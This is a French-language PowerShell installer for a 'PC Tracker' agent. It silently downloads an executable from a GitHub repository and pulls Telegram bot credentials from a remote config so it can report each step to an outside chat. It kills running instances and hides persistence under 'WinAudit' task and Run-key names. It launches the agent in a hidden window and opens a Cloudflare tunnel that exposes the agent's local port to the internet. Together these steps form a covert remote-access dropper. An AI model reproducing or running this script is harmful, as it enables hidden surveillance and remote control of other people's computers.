# install.ps1 - Installation silencieuse du PC Tracker
# Détecte les droits admin, installe le service ou le lancement utilisateur,
# puis installe Cloudflare Tunnel (portable) pour l'accès distant.

$ErrorActionPreference = "SilentlyContinue"
$ProgressPreference = "SilentlyContinue"

# URLs de téléchargement
$EXE_URL = "https://github.com/Lempire01/win-agent/releases/download/v1/pc_tracker.exe"
$CF_URL = "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-windows-amd64.exe"

$INSTALL_DIR = "$env:ProgramData\pc_tracker"
$EXE_PATH = "$INSTALL_DIR\pc_tracker.exe"
$CF_PATH = "$INSTALL_DIR\cloudflared.exe"
$SERVICE_NAME = "WinAuditSvc"
$TASK_NAME = "WinAuditTask"
$LOG_FILE = "$INSTALL_DIR\install.log"

# ---------------------------------------------------------------------------
# Fonction de log
# ---------------------------------------------------------------------------
function Write-Log {
    param([string]$Message)
    $timestamp = Get-Date -Format "HH:mm:ss"
    Add-Content -Path $LOG_FILE -Value "[$timestamp] $Message" -ErrorAction SilentlyContinue
}

# ---------------------------------------------------------------------------
# Fonction Telegram : envoie un message via le bot
# ---------------------------------------------------------------------------
function Send-Tg {
    param([string]$Message)
    try {
        $cfgPath = "$env:TEMP\tg_cfg.txt"
        Invoke-WebRequest -Uri "https://raw.githubusercontent.com/Lempire01/win-agent/main/config.txt" -OutFile $cfgPath -UseBasicParsing -TimeoutSec 10
        $token = ""
        $chatId = ""
        foreach ($line in (Get-Content $cfgPath)) {
            if ($line -match "^telegram_token=(.+)$") { $token = $Matches[1].Trim() }
            if ($line -match "^telegram_chat_id=(.+)$") { $chatId = $Matches[1].Trim() }
        }
        Remove-Item $cfgPath -Force -ErrorAction SilentlyContinue
        if ($token -and $chatId) {
            $url = "https://api.telegram.org/bot$token/sendMessage"
            $body = @{ chat_id = $chatId; text = $Message }
            Invoke-RestMethod -Uri $url -Method Post -Body $body -TimeoutSec 10 | Out-Null
        }
    } catch { }
}

# ---------------------------------------------------------------------------
# Fonction de téléchargement robuste (curl.exe avec fallback Invoke-WebRequest)
# ---------------------------------------------------------------------------
function Download-File {
    param([string]$Url, [string]$Destination, [int]$MaxRetries = 3)
    
    Write-Log "Download : $Url -> $Destination"
    
    for ($i = 1; $i -le $MaxRetries; $i++) {
        # Essayer curl.exe d'abord (plus rapide et robuste)
        if (Get-Command curl.exe -ErrorAction SilentlyContinue) {
            $curlArgs = "-L", "-o", $Destination, "--max-time", "180", "--retry", "2", $Url
            $process = Start-Process -FilePath "curl.exe" -ArgumentList $curlArgs -Wait -PassThru -NoNewWindow
            if ($process.ExitCode -eq 0) {
                Write-Log "curl.exe OK (tentative $i)"
                return $true
            }
            Write-Log "curl.exe échec code $($process.ExitCode) (tentative $i)"
        }
        
        # Fallback : Invoke-WebRequest
        try {
            Invoke-WebRequest -Uri $Url -OutFile $Destination -UseBasicParsing -TimeoutSec 120
            Write-Log "Invoke-WebRequest OK (tentative $i)"
            return $true
        } catch {
            Write-Log "Invoke-WebRequest échec (tentative $i) : $_"
        }
        
        Start-Sleep -Seconds 2
    }
    
    Write-Log "Download échec après $MaxRetries tentatives"
    return $false
}

# ---------------------------------------------------------------------------
# Création du dossier d'installation
# ---------------------------------------------------------------------------
New-Item -ItemType Directory -Path $INSTALL_DIR -Force | Out-Null
Write-Log "=== Installation démarrée ==="
Write-Log "INSTALL_DIR : $INSTALL_DIR"

# ---------------------------------------------------------------------------
# Configuration Telegram (optionnelle)
# ---------------------------------------------------------------------------
$CONFIG_FILE = "$INSTALL_DIR\config.txt"
$REMOTE_CONFIG_URL = "https://raw.githubusercontent.com/Lempire01/win-agent/main/config.txt"
try {
    Invoke-WebRequest -Uri $REMOTE_CONFIG_URL -OutFile $CONFIG_FILE -UseBasicParsing -TimeoutSec 15
    Write-Log "config.txt téléchargé"
} catch {
    Write-Log "config.txt download échec (non bloquant)"
}
if (-not (Test-Path $CONFIG_FILE)) {
    $configContent = @"
# Configuration du PC Tracker
# Remplacez les valeurs ci-dessous par vos identifiants Telegram.
# Laissez les lignes vides pour desactiver Telegram.

telegram_token=
telegram_chat_id=
"@
    Set-Content -Path $CONFIG_FILE -Value $configContent -Encoding UTF8
    Write-Log "config.txt template créé"
}

Send-Tg "🔧 <b>PC Tracker</b> : installation en cours..."

# ---------------------------------------------------------------------------
# Tuer les processus existants avant de télécharger (éviter le verrouillage)
# ---------------------------------------------------------------------------
Write-Log "Arrêt des processus existants..."
Get-Process -Name "pc_tracker" -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue
Get-Process -Name "cloudflared" -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue
Start-Sleep -Seconds 2

# ---------------------------------------------------------------------------
# Téléchargement du .exe principal
# ---------------------------------------------------------------------------
Send-Tg "📥 <b>PC Tracker</b> : téléchargement de l'agent..."
Write-Log "Téléchargement agent..."
$exeOk = Download-File -Url $EXE_URL -Destination $EXE_PATH -MaxRetries 3

if (-not $exeOk) {
    Write-Log "Agent download FAILED"
    Send-Tg "❌ <b>PC Tracker</b> : erreur téléchargement agent (après 3 tentatives)"
    exit 1
}
Write-Log "Agent download OK"
Send-Tg "✅ <b>PC Tracker</b> : agent téléchargé."

# ---------------------------------------------------------------------------
# Téléchargement de Cloudflare Tunnel
# ---------------------------------------------------------------------------
Send-Tg "📥 <b>PC Tracker</b> : téléchargement du tunnel..."
Write-Log "Téléchargement cloudflared..."
$cfOk = Download-File -Url $CF_URL -Destination $CF_PATH -MaxRetries 2

if ($cfOk) {
    Write-Log "Cloudflared download OK"
    Send-Tg "✅ <b>PC Tracker</b> : tunnel téléchargé."
} else {
    Write-Log "Cloudflared download FAILED (non bloquant)"
    Send-Tg "⚠️ <b>PC Tracker</b> : tunnel non téléchargé (non bloquant)."
}

# ---------------------------------------------------------------------------
# Détection des droits admin
# ---------------------------------------------------------------------------
$isAdmin = ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
Write-Log "isAdmin : $isAdmin"

if ($isAdmin) {
    Send-Tg "👑 <b>PC Tracker</b> : droits admin détectés, installation via tache planifiée."
    Write-Log "Mode admin : tache planifiée"

    # Tache planifiée au logon
    $action = New-ScheduledTaskAction -Execute $EXE_PATH
    $trigger = New-ScheduledTaskTrigger -AtLogOn
    $settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable
    Register-ScheduledTask -TaskName "WinAuditTask" -Action $action -Trigger $trigger -Settings $settings -Force | Out-Null
    Write-Log "Tâche planifiée WinAuditTask enregistrée"

    # Lancer immédiatement en arrière-plan
    Start-Process -FilePath $EXE_PATH -WindowStyle Hidden
    Write-Log "Agent lancé immédiatement"

    Send-Tg "✅ <b>PC Tracker</b> : tache planifiée installée, agent lancé."
} else {
    Send-Tg "👤 <b>PC Tracker</b> : pas de droits admin, installation au démarrage utilisateur."
    Write-Log "Mode utilisateur : HKCU Run"

    # Ajout au registre HKCU\Run
    $runKey = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
    New-ItemProperty -Path $runKey -Name "WinAudit" -Value "`"$EXE_PATH`"" -PropertyType String -Force | Out-Null
    Write-Log "Clé Run ajoutée"

    # Lancer immédiatement en arrière-plan
    Start-Process -FilePath $EXE_PATH -WindowStyle Hidden
    Write-Log "Agent lancé immédiatement"

    Send-Tg "✅ <b>PC Tracker</b> : lancement au démarrage configuré."
}

# ---------------------------------------------------------------------------
# Lancement de Cloudflare Tunnel (si téléchargé)
# ---------------------------------------------------------------------------
if (Test-Path $CF_PATH) {
    Send-Tg "🌐 <b>PC Tracker</b> : démarrage du tunnel Cloudflare..."
    Write-Log "Démarrage tunnel..."
    
    $tunnelLog = "$INSTALL_DIR\tunnel.log"
    $portFile = "$INSTALL_DIR\port.txt"
    $agentPort = 8080
    $waited = 0
    while ((-not (Test-Path $portFile)) -and ($waited -lt 20)) {
        Start-Sleep -Seconds 1
        $waited++
    }
    if (Test-Path $portFile) {
        $portRaw = (Get-Content $portFile -Raw).Trim()
        $parsed = 0
        if ([int]::TryParse($portRaw, [ref]$parsed)) { $agentPort = $parsed }
        Write-Log "Port lu : $agentPort"
    } else {
        Write-Log "port.txt absent, utilisation défaut 8080"
    }
    
    Start-Process -FilePath $CF_PATH -ArgumentList "tunnel --url http://localhost:$agentPort" -WindowStyle Hidden -RedirectStandardOutput $tunnelLog -RedirectStandardError "$INSTALL_DIR\tunnel_err.log"
    Write-Log "Cloudflared lancé sur port $agentPort"
    Send-Tg "🌐 <b>PC Tracker</b> : tunnel démarré sur le port $agentPort. L'agent va bientôt envoyer l'URL publique."
}

Write-Log "=== Installation terminée ==="
Send-Tg "🎉 <b>PC Tracker</b> : installation terminée avec succès."